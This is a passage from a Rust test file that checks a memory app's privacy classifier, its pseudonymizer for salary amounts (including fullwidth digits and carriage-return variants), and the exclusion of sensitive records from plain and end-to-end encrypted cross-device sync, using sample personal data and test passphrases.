                "name scrubbed leaked Alice: {scrubbed_nm}"
            );
            let v10_nm = aemeath_core::scrub_search_summary_for_v10(name_input);
            assert!(!v10_nm.contains("Alice"), "name v10 leaked Alice: {v10_nm}");
        }

        // Exact 3-way health scope parity: "健康" -> L0 + ["health"]; "我喜欢吃海鲜" -> NOT "health"; "对海鲜过敏" -> L2 + ["health"]
        let health_l0 = PrivacySensitivityClassifier::classify("健康", "fact");
        assert_eq!(health_l0.tier, MemorySensitivityTier::L0General);
        assert!(health_l0.scopes.iter().any(|s| s == "health"));
        let seafood_like = PrivacySensitivityClassifier::classify("我喜欢吃海鲜", "fact");
        assert!(
            !seafood_like.scopes.iter().any(|s| s == "health"),
            "我喜欢吃海鲜 must NOT get health scope: {:?}",
            seafood_like.scopes
        );
        let seafood_allergy = PrivacySensitivityClassifier::classify("对海鲜过敏", "fact");
        assert_eq!(
            seafood_allergy.tier,
            MemorySensitivityTier::L2SensitivePrivate
        );
        assert!(seafood_allergy.scopes.iter().any(|s| s == "health"));
        let unhealthy_sub = PrivacySensitivityClassifier::classify("unhealthy habits", "fact");
        assert!(
            !unhealthy_sub.scopes.iter().any(|s| s == "health"),
            "word-bounded health regex must not match 'unhealthy': {:?}",
            unhealthy_sub.scopes
        );

        // Plain sync MUST exclude 4-space, fullwidth-digit, fullwidth-space, and NBSP finance records
        let mgr_plain = make_manager();
        let plain_dir = tempdir().unwrap();
        for (id, text) in [
            ("r10-4sp", four_spaces),
            ("r10-fw", fw_text),
            ("r10-fwsp", "My pay\u{3000}～ 9500 (previously 8200)"),
            ("r10-nbsp", "My pay\u{00A0}～ 9500"),
        ] {
            mgr_plain
                .db()
                .upsert_memory_item(&CanonicalMemoryItem {
                    id: id.into(),
                    category: "fact".into(),
                    content: text.into(),
                    sensitivity_tier: "L0".into(),
                    scope_tags: r#"["general"]"#.into(),
                    status: "active".into(),
                    revision: 1,
                    created_at_utc: "2026-06-01T00:00:00Z".into(),
                    updated_at_utc: "2026-06-01T00:00:00Z".into(),
                    valid_from_utc: "2026-06-01T00:00:00Z".into(),
                    ..Default::default()
                })
                .unwrap();
        }
        CrossDeviceSyncService::new(mgr_plain)
            .sync_now(plain_dir.path(), "dev-r10-plain", None)
            .unwrap();
        let raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-r10-plain.jsonl"))
                .unwrap();
        let env: serde_json::Value = serde_json::from_str(raw.trim()).unwrap();
        let payload: serde_json::Value =
            serde_json::from_str(env["payloadJson"].as_str().unwrap()).unwrap();
        assert!(payload["memories"].as_array().unwrap().is_empty());

        // 4. Round 11 P0-09: real E2EE envelope importing L2 encrypted rows (both plaintext-carried E2EE
        //    and summary-only encrypted L2) MUST scrub fullwidth decimals ("８．５", "USD ９，５００．５")
        //    from stored search_summary, entities_json, and memory_fts!
        {
            use aes_gcm::aead::{AeadInPlace, KeyInit};
            use aes_gcm::{Aes256Gcm, Nonce};
            use base64::engine::general_purpose::STANDARD as B64;
            use base64::Engine;
            use hmac::Hmac;
            use pbkdf2::pbkdf2;
            use sha2::Sha256;

            let sync_dir = tempdir().unwrap();
            let dev_dir = sync_dir.path().join("devices");
            std::fs::create_dir_all(&dev_dir).unwrap();
            let rx_mgr = make_manager();
            let pass = "r11-e2ee-test-pass";
            let salt = [0x33u8; 16];
            let nonce = [0x44u8; 12];
            let mut key = [0u8; 32];
            let _ = pbkdf2::<Hmac<Sha256>>(pass.as_bytes(), &salt, 100_000, &mut key);
            let cipher = Aes256Gcm::new_from_slice(&key).unwrap();

            let e2ee_payload = serde_json::json!({
                "memories": [
                    {
                        "id": "r11-e2ee-l2-summary-only",
                        "category": "fact",
                        "memoryKey": "",
                        "content": "[Encrypted Private Memory]",
                        "sensitivityTier": "L2",
                        "scopeTagsJson": "[\"finance\"]",
                        "searchSummary": "My pay is (previously ８．５)",
                        "status": "active",
                        "revision": 1,
                        "createdAtUtc": "2026-06-01T00:00:00Z",
                        "updatedAtUtc": "2026-06-01T00:00:00Z",
                        "validFromUtc": "2026-06-01T00:00:00Z"
                    },
                    {
                        "id": "r11-e2ee-l2-fullwidth",
                        "category": "fact",
                        "memoryKey": "",
                        "content": "My pay is USD ９，５００．５ (previously ８．５)",
                        "sensitivityTier": "L2",
                        "scopeTagsJson": "[\"finance\"]",
                        "searchSummary": "",
                        "status": "active",
                        "revision": 1,
                        "createdAtUtc": "2026-06-01T00:00:00Z",
                        "updatedAtUtc": "2026-06-01T00:00:00Z",
                        "validFromUtc": "2026-06-01T00:00:00Z"
                    }
                ],
                "reminders": [],
                "threads": [],
                "messages": []
            });
            let mut buf = serde_json::to_vec(&e2ee_payload).unwrap();
            let aad = build_envelope_aad("peer-r11-e2ee", 2, 1, true);
            let tag = cipher
                .encrypt_in_place_detached(Nonce::from_slice(&nonce), &aad, &mut buf)
                .unwrap();
            let env_e2ee = serde_json::json!({
                "schemaVersion": 2,
                "deviceId": "peer-r11-e2ee",
                "deviceName": "PeerR11",
                "exportedAtUtc": "2026-06-01T00:00:00Z",
                "seq": 1,
                "envelopeAadVersion": 1,
                "encrypted": true,
                "payloadJson": "",
                "saltBase64": B64.encode(salt),
                "nonceBase64": B64.encode(nonce),
                "ciphertextBase64": B64.encode(&buf),
                "tagBase64": B64.encode(tag)
            });
            std::fs::write(dev_dir.join("peer-r11-e2ee.jsonl"), format!("{env_e2ee}\n")).unwrap();
            let rep = CrossDeviceSyncService::new(rx_mgr.clone())
                .sync_now(sync_dir.path(), "dev-r11-rx", Some(pass))
                .unwrap();
            assert_eq!(rep.imported_memories, 2);

            for id in ["r11-e2ee-l2-summary-only", "r11-e2ee-l2-fullwidth"] {
                let got = rx_mgr.db().get_memory_by_id(id).unwrap().unwrap();
                assert!(got.is_encrypted, "{id} MUST be stored encrypted at rest");
                assert_eq!(got.sensitivity_tier, "L2");
                for bad in ["８．５", "５００．５", "９，５００", "８", "５"] {
                    assert!(
                        !got.search_summary.contains(bad),
                        "{id} search_summary leaked '{bad}': {}",
                        got.search_summary
                    );
                    assert!(
                        !got.entities_json.contains(bad),
                        "{id} entities_json leaked '{bad}': {}",
                        got.entities_json
                    );
                }
            }
            for q in ["８．５", "５００", "９"] {
                assert!(
                    rx_mgr.db().search_memory_fts(q, 10).unwrap().is_empty(),
                    "E2EE L2 FTS leaked '{q}'"
                );
            }
        }
    }

    #[test]
    fn v811_r11_p0_01_p0_05_p0_06_fullwidth_decimals_name_plain_sync_medical_category_and_cr_parity(
    ) {
        // 1. P0-01: fullwidth comma/decimal & single-digit decimals completely scrubbed across all entrypoints
        for (input, forbidden) in [
            ("My pay is (previously ８．５)", vec!["８．５", "８", "５"]),
            ("My pay is (previously 8k)", vec!["8k", "8"]),
            ("My pay is (previously 8200k)", vec!["8200k", "8200"]),
            ("My pay is (previously 8万)", vec!["8万", "8"]),
            ("My pay\r9500 (previously 8200)", vec!["9500", "8200"]),
            (
                "USD ９，５００．５",
                vec!["９，５００．５", "５００．５", "９", "５"],
            ),
            (
                "９，５００．５ 元",
                vec!["９，５００．５", "５００．５", "９", "５"],
            ),
            ("My pay is USD 9500 (previously 8.5)", vec!["9500", "8.5"]),
        ] {
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            let summary =
                ReversiblePseudonymizer::build_safe_search_summary(input, &["finance".to_string()]);
            let v10_out = aemeath_core::scrub_search_summary_for_v10_with_scopes(
                input,
                &["finance".to_string()],
            );
            for bad in &forbidden {
                assert!(
                    !scrubbed.contains(bad),
                    "scrubbed leaked '{bad}' for '{input}': {scrubbed}"
                );
                assert!(
                    !summary.contains(bad),
                    "summary leaked '{bad}' for '{input}': {summary}"
                );
                assert!(
                    !v10_out.contains(bad),
                    "v10 scrub leaked '{bad}' for '{input}': {v10_out}"
                );
            }
            assert_eq!(
                map.restore(&scrubbed),
                aemeath_core::collapse_horizontal_whitespace(input)
            );
        }
        // Verify non-keyword cases still preserve "2026" and "Room 500"
        let mut map_yr = PseudonymMap::default();
        let sc_yr = ReversiblePseudonymizer::pseudonymize("In 2026 USD 42000", &mut map_yr);
        assert!(sc_yr.contains("2026") && !sc_yr.contains("42000"));
        assert!(ReversiblePseudonymizer::build_safe_search_summary(
            "In 2026 USD 42000",
            &["finance".to_string()]
        )
        .contains("2026"));
        let mut map_rm = PseudonymMap::default();
        let sc_rm = ReversiblePseudonymizer::pseudonymize("Room 500 £250", &mut map_rm);
        assert!(sc_rm.contains("Room 500") && !sc_rm.contains("250"));
        assert!(ReversiblePseudonymizer::build_safe_search_summary(
            "Room 500 £250",
            &["finance".to_string()]
        )
        .contains("Room 500"));

        // 2. P0-05 / P0-06: "My name    is    Alice Chen" -> L2 and EXCLUDED from real Rust plain sync export!
        let name_cls =
            PrivacySensitivityClassifier::classify("My name    is    Alice Chen", "fact");
        assert_eq!(name_cls.tier, MemorySensitivityTier::L2SensitivePrivate);
        let name_colon_cls =
            PrivacySensitivityClassifier::classify("My name is: Alice Smith", "fact");
        assert_eq!(
            name_colon_cls.tier,
            MemorySensitivityTier::L2SensitivePrivate
        );

        let mgr_plain = make_manager();
        let plain_dir = tempdir().unwrap();
        for (id, text, cat) in [
            ("r11-plain-name", "My name    is    Alice Chen", "fact"),
            ("r11-plain-medical", "OK", "medical"),
            ("r11-plain-cr", "My\rpay ～ 9500 (previously 8200)", "fact"),
            ("r11-plain-cr-sep", "My pay\r9500 (previously 8200)", "fact"),
            ("r11-plain-fw-usd", "USD ９，５００．５", "fact"),
        ] {
            mgr_plain
                .db()
                .upsert_memory_item(&CanonicalMemoryItem {
                    id: id.into(),
                    category: cat.into(),
                    content: text.into(),
                    sensitivity_tier: "L0".into(),
                    scope_tags: r#"["general"]"#.into(),
                    status: "active".into(),
                    revision: 1,
                    created_at_utc: "2026-06-01T00:00:00Z".into(),
                    updated_at_utc: "2026-06-01T00:00:00Z".into(),
                    valid_from_utc: "2026-06-01T00:00:00Z".into(),
                    ..Default::default()
                })
                .unwrap();
        }
        CrossDeviceSyncService::new(mgr_plain)
            .sync_now(plain_dir.path(), "dev-r11-plain", None)
            .unwrap();
        let raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-r11-plain.jsonl"))
                .unwrap();
        let env: serde_json::Value = serde_json::from_str(raw.trim()).unwrap();
        let payload: serde_json::Value =
            serde_json::from_str(env["payloadJson"].as_str().unwrap()).unwrap();
        assert!(
            payload["memories"].as_array().unwrap().is_empty(),
            "Plain sync MUST exclude name, medical category, standalone-CR pay, and fullwidth USD: {payload}"
        );

        // 3. P0-05 / P0-06 exact 3-way parity checks
        let med_cls = PrivacySensitivityClassifier::classify("OK", "medical");
        assert_eq!(med_cls.tier, MemorySensitivityTier::L2SensitivePrivate);
        assert_eq!(med_cls.scopes, vec!["health".to_string()]);

        let dining_cls = PrivacySensitivityClassifier::classify("我喜欢吃海鲜", "fact");
        assert_eq!(dining_cls.scopes, vec!["dining".to_string()]);

        let health_cls = PrivacySensitivityClassifier::classify("健康", "fact");
        assert_eq!(health_cls.tier, MemorySensitivityTier::L0General);
        assert_eq!(health_cls.scopes, vec!["health".to_string()]);

        for cr_pay in [
            "My\rpay ～ 9500 (previously 8200)",
            "My pay\r9500 (previously 8200)",
        ] {
            let cr_cls = PrivacySensitivityClassifier::classify(cr_pay, "fact");
            assert_eq!(
                cr_cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "{cr_pay}"
            );
            assert!(cr_cls.scopes.iter().any(|s| s == "finance"), "{cr_pay}");
            let mut cr_map = PseudonymMap::default();
            let cr_scrub = ReversiblePseudonymizer::pseudonymize(cr_pay, &mut cr_map);
            assert!(
                !cr_scrub.contains("9500") && !cr_scrub.contains("8200"),
                "{cr_scrub}"
            );
        }
    }

    #[test]
    fn v811_r12_p0_01_p0_05_p0_06_p0_09_unified_finance_classify_plain_sync_and_e2ee_scope_upgrade()
    {
        // 1. P0-01 / P0-05 / P0-06: Parenthetical/secondary finance amounts (fullwidth decimal, shorthand units,
        //    and non-filler numeric phrasing) ALL classify as (L2SensitivePrivate, ["finance"]), mask cleanly,
        //    and are excluded from real Rust plain sync export!
        let l2_finance_cases = [
            (
                "r12-fw-dec",
                "My pay is (previously ８．５)",
                vec!["８．５", "８", "５"],
            ),
            ("r12-8k", "My pay is (previously 8k)", vec!["8k", "8"]),
            (
                "r12-8200k",
                "My pay is (previously 8200k)",
                vec!["8200k", "8200"],
            ),
            ("r12-8wan", "My pay is (previously 8万)", vec!["8万", "8"]),
            (
                "r12-from-2000",
                "My salary is from 2000 to 3000",
                vec!["2000", "3000"],
            ),
            ("r12-by-2000", "My salary rose by 2000", vec!["2000"]),
        ];
        for (_, text, forbidden) in &l2_finance_cases {
            let cls = PrivacySensitivityClassifier::classify(text, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{text}'"
            );
            assert_eq!(
                cls.scopes,
                vec!["finance".to_string()],
                "Expected [\"finance\"] scope for '{text}'"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(text, &mut map);
            let summary = ReversiblePseudonymizer::build_safe_search_summary(text, &cls.scopes);
            for bad in forbidden {
                assert!(
                    !scrubbed.contains(bad),
                    "scrubbed leaked '{bad}' for '{text}': {scrubbed}"
                );
                assert!(
                    !summary.contains(bad),
                    "summary leaked '{bad}' for '{text}': {summary}"
                );
            }
            assert_eq!(
                map.restore(&scrubbed),
                aemeath_core::collapse_horizontal_whitespace(text)
            );
        }

        // Plain sync MUST exclude all parenthetical/secondary finance records even if stored as legacy L0/general
        let mgr_plain = make_manager();
        let plain_dir = tempdir().unwrap();
        for (id, text, _) in &l2_finance_cases {
            mgr_plain
                .db()
                .upsert_memory_item(&CanonicalMemoryItem {
                    id: (*id).into(),
                    category: "fact".into(),
                    content: (*text).into(),
                    sensitivity_tier: "L0".into(),
                    scope_tags: r#"["general"]"#.into(),
                    status: "active".into(),
                    revision: 1,
                    created_at_utc: "2026-06-01T00:00:00Z".into(),
                    updated_at_utc: "2026-06-01T00:00:00Z".into(),
                    valid_from_utc: "2026-06-01T00:00:00Z".into(),
                    ..Default::default()
                })
                .unwrap();
        }
        CrossDeviceSyncService::new(mgr_plain)
            .sync_now(plain_dir.path(), "dev-r12-plain", None)
            .unwrap();
        let raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-r12-plain.jsonl"))
                .unwrap();
        let env: serde_json::Value = serde_json::from_str(raw.trim()).unwrap();
        let payload: serde_json::Value =
            serde_json::from_str(env["payloadJson"].as_str().unwrap()).unwrap();
        assert!(
            payload["memories"].as_array().unwrap().is_empty(),
            "Plain sync MUST exclude parenthetical/shorthand finance amounts: {payload}"
        );

        // 2. Non-amount pay statements MUST remain L0 + ["general"] and preserve non-finance year/room context!
        for safe_text in ["My pay is fair", "My pay is discussed in 2026"] {
            let cls = PrivacySensitivityClassifier::classify(safe_text, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L0General,
                "Expected L0 for '{safe_text}'"
            );
            assert_eq!(
                cls.scopes,
                vec!["general".to_string()],
                "Expected [\"general\"] for '{safe_text}'"
            );
        }
        let mut yr_map = PseudonymMap::default();
        let yr_scrub =
            ReversiblePseudonymizer::pseudonymize("My pay is discussed in 2026", &mut yr_map);
        assert_eq!(yr_scrub, "My pay is discussed in 2026");
        assert!(ReversiblePseudonymizer::build_safe_search_summary(
            "My pay is discussed in 2026",
            &["general".to_string()]
        )
        .contains("2026"));
        assert!(aemeath_core::scrub_search_summary_for_v10_with_scopes(
            "In 2026 USD 42000",
            &["finance".to_string()]
        )
        .contains("2026"));
        assert!(aemeath_core::scrub_search_summary_for_v10_with_scopes(
            "Room 500 £250",
            &["finance".to_string()]
        )
        .contains("Room 500"));

        // 3. P0-09: real E2EE AES-GCM sync import of legacy L2 rows with scopeTagsJson=["general"]
        //    and finance content/summary ("My pay is USD 1000000000 (previously 8200)") MUST upgrade
        //    persisted scope_tags to ["finance"] with zero 1000000000/8200 in summary, entities, or FTS!
        {
            use aes_gcm::aead::{AeadInPlace, KeyInit};
            use aes_gcm::{Aes256Gcm, Nonce};
            use base64::engine::general_purpose::STANDARD as B64;
            use base64::Engine;
            use hmac::Hmac;
            use pbkdf2::pbkdf2;
            use sha2::Sha256;

            let sync_dir = tempdir().unwrap();
            let dev_dir = sync_dir.path().join("devices");
            std::fs::create_dir_all(&dev_dir).unwrap();
            let rx_mgr = make_manager();
            let pass = "r12-e2ee-scope-upgrade-pass";
            let salt = [0x55u8; 16];
            let nonce = [0x66u8; 12];
            let mut key = [0u8; 32];
            let _ = pbkdf2::<Hmac<Sha256>>(pass.as_bytes(), &salt, 100_000, &mut key);
            let cipher = Aes256Gcm::new_from_slice(&key).unwrap();

            let e2ee_payload = serde_json::json!({
                "memories": [
                    {
                        "id": "r12-e2ee-general-plaintext",
                        "category": "fact",
                        "memoryKey": "",
                        "content": "My pay is USD 1000000000 (previously 8200)",
                        "sensitivityTier": "L2",
                        "scopeTagsJson": "[\"general\"]",
                        "searchSummary": "",
                        "status": "active",
                        "revision": 1,
                        "createdAtUtc": "2026-06-01T00:00:00Z",
                        "updatedAtUtc": "2026-06-01T00:00:00Z",
                        "validFromUtc": "2026-06-01T00:00:00Z"
                    },
                    {
                        "id": "r12-e2ee-general-summary-only",
                        "category": "fact",
                        "memoryKey": "",
                        "content": "[Encrypted Private Memory]",
                        "sensitivityTier": "L2",
                        "scopeTagsJson": "[\"general\"]",
                        "searchSummary": "My pay is USD 1000000000 (previously 8200)",
                        "status": "active",
                        "revision": 1,
                        "createdAtUtc": "2026-06-01T00:00:00Z",
                        "updatedAtUtc": "2026-06-01T00:00:00Z",
                        "validFromUtc": "2026-06-01T00:00:00Z"
                    }
                ],
                "reminders": [],
                "threads": [],
                "messages": []
            });
            let mut buf = serde_json::to_vec(&e2ee_payload).unwrap();
            let aad = build_envelope_aad("peer-r12-e2ee", 2, 1, true);
            let tag = cipher
                .encrypt_in_place_detached(Nonce::from_slice(&nonce), &aad, &mut buf)
                .unwrap();
            let env_e2ee = serde_json::json!({
                "schemaVersion": 2,
                "deviceId": "peer-r12-e2ee",
                "deviceName": "PeerR12",
                "exportedAtUtc": "2026-06-01T00:00:00Z",
                "seq": 1,
                "envelopeAadVersion": 1,
                "encrypted": true,
                "payloadJson": "",
                "saltBase64": B64.encode(salt),
                "nonceBase64": B64.encode(nonce),
                "ciphertextBase64": B64.encode(&buf),
                "tagBase64": B64.encode(tag)
            });
            std::fs::write(dev_dir.join("peer-r12-e2ee.jsonl"), format!("{env_e2ee}\n")).unwrap();
            let rep = CrossDeviceSyncService::new(rx_mgr.clone())
                .sync_now(sync_dir.path(), "dev-r12-rx", Some(pass))
                .unwrap();
            assert_eq!(rep.imported_memories, 2);

            for id in [
                "r12-e2ee-general-plaintext",
                "r12-e2ee-general-summary-only",
            ] {
                let got = rx_mgr.db().get_memory_by_id(id).unwrap().unwrap();
                assert!(got.is_encrypted);
                assert_eq!(got.sensitivity_tier, "L2");
                assert_eq!(
                    got.scope_tags, r#"["finance"]"#,
                    "{id} MUST upgrade legacy general scope_tags to [\"finance\"]!"
                );
                for bad in ["1000000000", "8200"] {
                    assert!(
                        !got.search_summary.contains(bad),
                        "{id} search_summary leaked '{bad}': {}",
                        got.search_summary
                    );
                    assert!(
                        !got.entities_json.contains(bad),
                        "{id} entities_json leaked '{bad}': {}",
                        got.entities_json
                    );
                    assert!(
                        rx_mgr.db().search_memory_fts(bad, 10).unwrap().is_empty(),
                        "{id} FTS leaked '{bad}'!"
                    );
                }
            }
        }
    }

    #[test]
    fn v811_r13_p0_01_p0_05_p0_06_p0_09_atomic_crlf_paragraphs_circa_year_pay_colon_and_summary_scope_parity(
    ) {
        // 1. P0-01 / P0-05 / P0-06: Single Windows CRLF MUST stay inside ONE paragraph (never split
        //    as blank-line break!), and `pay:` + parenthesized amount classifies L2/["finance"],
        //    masks cleanly, and is excluded from real Rust plain sync export!
        let crlf_and_colon_cases = [
            ("r13-crlf-pay", "My pay is\r\n(previously 8200)", "8200"),
            ("r13-crlf-colon", "My pay:\r\n(previously 8200)", "8200"),
            ("r13-pay-colon", "My pay: (previously 8200)", "8200"),
            ("r13-pay-up-to", "My pay up to (previously 8200)", "8200"),
        ];
        for (_, text, secret_num) in &crlf_and_colon_cases {
            let cls = PrivacySensitivityClassifier::classify(text, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{text}'"
            );
            assert_eq!(
                cls.scopes,
                vec!["finance".to_string()],
                "Expected [\"finance\"] for '{text}'"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(text, &mut map);
            assert!(
                !scrubbed.contains(secret_num),
                "scrubbed leaked '{secret_num}' for '{text}': {scrubbed}"
            );
            assert_eq!(
                map.restore(&scrubbed),
                aemeath_core::collapse_horizontal_whitespace(text)
            );
            let summary = ReversiblePseudonymizer::build_safe_search_summary(text, &cls.scopes);
            assert!(
                !summary.contains(secret_num),
                "summary leaked '{secret_num}' for '{text}': {summary}"
            );
        }

        // Plain sync MUST exclude single-CRLF and pay-colon records even if stored as legacy L0/general
        let mgr_plain = make_manager();
        let plain_dir = tempdir().unwrap();
        for (id, text, _) in &crlf_and_colon_cases {
            mgr_plain
                .db()
                .upsert_memory_item(&CanonicalMemoryItem {
                    id: (*id).into(),
                    category: "fact".into(),
                    content: (*text).into(),
                    sensitivity_tier: "L0".into(),
                    scope_tags: r#"["general"]"#.into(),
                    status: "active".into(),
                    revision: 1,
                    created_at_utc: "2026-06-01T00:00:00Z".into(),
                    updated_at_utc: "2026-06-01T00:00:00Z".into(),
                    valid_from_utc: "2026-06-01T00:00:00Z".into(),
                    ..Default::default()
                })
                .unwrap();
        }
        CrossDeviceSyncService::new(mgr_plain)
            .sync_now(plain_dir.path(), "dev-r13-plain", None)
            .unwrap();
        let raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-r13-plain.jsonl"))
                .unwrap();
        let env: serde_json::Value = serde_json::from_str(raw.trim()).unwrap();
        let payload: serde_json::Value =
            serde_json::from_str(env["payloadJson"].as_str().unwrap()).unwrap();
        assert!(
            payload["memories"].as_array().unwrap().is_empty(),
            "Plain sync MUST exclude single-CRLF and pay-colon finance records: {payload}"
        );

        // 2. Multi-paragraph blank-line isolation across LF, CRLF, and lone CR:
        //    Para 1 masks `8k`, Para 2 preserves `Reference 9500`; and `My pay:\r\n\r\n9500` stays L0!
        for sep in ["\n\n", "\r\n\r\n", "\r\r"] {
            let multi = format!("My pay is (previously 8k){sep}Reference 9500");
            let cls = PrivacySensitivityClassifier::classify(&multi, "fact");
            assert_eq!(cls.tier, MemorySensitivityTier::L2SensitivePrivate);
            assert_eq!(cls.scopes, vec!["finance".to_string()]);
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(&multi, &mut map);
            assert!(!scrubbed.contains("8k"), "Para 1 must mask 8k: {scrubbed}");
            assert!(
                scrubbed.contains("Reference 9500"),
                "Para 2 must preserve Reference 9500 across '{sep:?}': {scrubbed}"
            );
            assert_eq!(map.restore(&scrubbed), multi);

            let separated_pay = format!("My pay:{sep}9500");
            let sep_cls = PrivacySensitivityClassifier::classify(&separated_pay, "fact");
            assert_eq!(
                sep_cls.tier,
                MemorySensitivityTier::L0General,
                "Blank-line separator '{sep:?}' MUST NOT cross paragraph boundary"
            );
            let mut sep_map = PseudonymMap::default();
            assert_eq!(
                ReversiblePseudonymizer::pseudonymize(&separated_pay, &mut sep_map),
                separated_pay
            );
        }

        // 3. Non-finance year/label guard parity (`circa`, `年`, `rm`, `apt`, `bldg`, `section`, `ver`, `issue`, `pr`)
        for (safe_text, preserved_token) in [
            ("My pay: fair", "fair"),
            ("My pay is discussed circa 2026", "2026"),
            ("My pay is discussed in 2026年", "2026"),
            ("My pay is reviewed at Rm. 500", "500"),
            ("My pay is reviewed at Apt 12", "12"),
            ("My pay is reviewed at Bldg. 40", "40"),
            ("My pay is covered in Section 30", "30"),
            ("My pay is tracked in Ver. 20", "20"),
            ("My pay is tracked in Issue #42", "42"),
            ("My pay is tracked in PR #99", "99"),
        ] {
            let cls = PrivacySensitivityClassifier::classify(safe_text, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L0General,
                "Expected L0 for '{safe_text}'"
            );
            assert_eq!(
                cls.scopes,
                vec!["general".to_string()],
                "Expected [\"general\"] for '{safe_text}'"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(safe_text, &mut map);
            assert!(
                scrubbed.contains(preserved_token),
                "Expected '{preserved_token}' preserved in '{safe_text}', got: {scrubbed}"
            );
            let summary =
                ReversiblePseudonymizer::build_safe_search_summary(safe_text, &cls.scopes);
            assert!(
                summary.contains(preserved_token),
                "Expected '{preserved_token}' preserved in summary for '{safe_text}', got: {summary}"
            );
        }

        // 4. P0-09: E2EE sync import of summary-only L2 row with "My pay is fair" keeps ["general"],
        //    while "My pay is (previously ８．５)" upgrades ["general"] -> ["finance"] and scrubs ８．５!
        {
            use aes_gcm::aead::{AeadInPlace, KeyInit};
            use aes_gcm::{Aes256Gcm, Nonce};
            use base64::engine::general_purpose::STANDARD as B64;
            use base64::Engine;
            use hmac::Hmac;
            use pbkdf2::pbkdf2;
            use sha2::Sha256;

            let sync_dir = tempdir().unwrap();
            let dev_dir = sync_dir.path().join("devices");
            std::fs::create_dir_all(&dev_dir).unwrap();
            let rx_mgr = make_manager();
            let pass = "r13-e2ee-summary-scope-pass";
            let salt = [0x77u8; 16];
            let nonce = [0x88u8; 12];
            let mut key = [0u8; 32];
            let _ = pbkdf2::<Hmac<Sha256>>(pass.as_bytes(), &salt, 100_000, &mut key);
            let cipher = Aes256Gcm::new_from_slice(&key).unwrap();

            let e2ee_payload = serde_json::json!({
                "memories": [
                    {
                        "id": "r13-e2ee-pay-fair",
                        "category": "fact",
                        "memoryKey": "",
                        "content": "[Encrypted Private Memory]",
                        "sensitivityTier": "L2",
                        "scopeTagsJson": "[\"general\"]",
                        "searchSummary": "My pay is fair",
                        "status": "active",
                        "revision": 1,
                        "createdAtUtc": "2026-06-01T00:00:00Z",
                        "updatedAtUtc": "2026-06-01T00:00:00Z",
                        "validFromUtc": "2026-06-01T00:00:00Z"
                    },
                    {
                        "id": "r13-e2ee-pay-fw-dec",
                        "category": "fact",
                        "memoryKey": "",
                        "content": "[Encrypted Private Memory]",
                        "sensitivityTier": "L2",
                        "scopeTagsJson": "[\"general\"]",
                        "searchSummary": "My pay is (previously ８．５)",
                        "status": "active",
                        "revision": 1,
                        "createdAtUtc": "2026-06-01T00:00:00Z",
                        "updatedAtUtc": "2026-06-01T00:00:00Z",
                        "validFromUtc": "2026-06-01T00:00:00Z"
                    }
                ],
                "reminders": [],
                "threads": [],
                "messages": []
            });
            let mut buf = serde_json::to_vec(&e2ee_payload).unwrap();
            let aad = build_envelope_aad("peer-r13-e2ee", 2, 1, true);
            let tag = cipher
                .encrypt_in_place_detached(Nonce::from_slice(&nonce), &aad, &mut buf)
                .unwrap();
            let env_e2ee = serde_json::json!({
                "schemaVersion": 2,
                "deviceId": "peer-r13-e2ee",
                "deviceName": "PeerR13",
                "exportedAtUtc": "2026-06-01T00:00:00Z",
                "seq": 1,
                "envelopeAadVersion": 1,
                "encrypted": true,
                "payloadJson": "",
                "saltBase64": B64.encode(salt),
                "nonceBase64": B64.encode(nonce),
                "ciphertextBase64": B64.encode(&buf),
                "tagBase64": B64.encode(tag)
            });
            std::fs::write(dev_dir.join("peer-r13-e2ee.jsonl"), format!("{env_e2ee}\n")).unwrap();
            let rep = CrossDeviceSyncService::new(rx_mgr.clone())
                .sync_now(sync_dir.path(), "dev-r13-rx", Some(pass))
                .unwrap();
            assert_eq!(rep.imported_memories, 2);

            let fair_row = rx_mgr
                .db()
                .get_memory_by_id("r13-e2ee-pay-fair")
                .unwrap()
                .unwrap();
            assert!(fair_row.is_encrypted);
            assert_eq!(fair_row.sensitivity_tier, "L2");
            assert_eq!(
                fair_row.scope_tags, r#"["general"]"#,
                "'My pay is fair' summary MUST NOT falsely upgrade to finance!"
            );

            let fw_row = rx_mgr
                .db()
                .get_memory_by_id("r13-e2ee-pay-fw-dec")
                .unwrap()
                .unwrap();
            assert!(fw_row.is_encrypted);
            assert_eq!(fw_row.sensitivity_tier, "L2");
            assert_eq!(
                fw_row.scope_tags, r#"["finance"]"#,
                "'My pay is (previously ８．５)' summary MUST upgrade to [\"finance\"]!"
            );
            for bad in ["８．５", "８", "５"] {
                assert!(
                    !fw_row.search_summary.contains(bad),
                    "{}",
                    fw_row.search_summary
                );
                assert!(
                    !fw_row.entities_json.contains(bad),
                    "{}",
                    fw_row.entities_json
                );
            }
            assert!(rx_mgr
                .db()
                .search_memory_fts("８．５", 10)
                .unwrap()
                .is_empty());
        }
    }

    #[test]
    fn v9_post_gate_touch_never_inflates_blocked_work_mode_or_off_scope_l2_and_skips_suppressed() {
        let mgr = make_manager();
        let l0_work = mgr
            .add_or_evolve_memory(
                "Project backend uses Rust Cargo workspace and SQLite WAL",
                "work",
                "semantic",
                "work.rust",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.95,
                0.90,
            )
            .unwrap()
            .unwrap();
        let l1_personal = mgr
            .add_or_evolve_memory(
                "I love iced caramel latte coffee during weekend gaming",
                "preference",
                "belief",
                "pref.latte",
                Some(MemorySensitivityTier::L1PersonalPreference),
                "user",
                0.90,
                0.85,
            )
            .unwrap()
            .unwrap();
        let l2_health = mgr
            .add_or_evolve_memory(
                "我叫林晓明，对花生严重过敏，住在朝阳区建国路88号",
                "health",
                "belief",
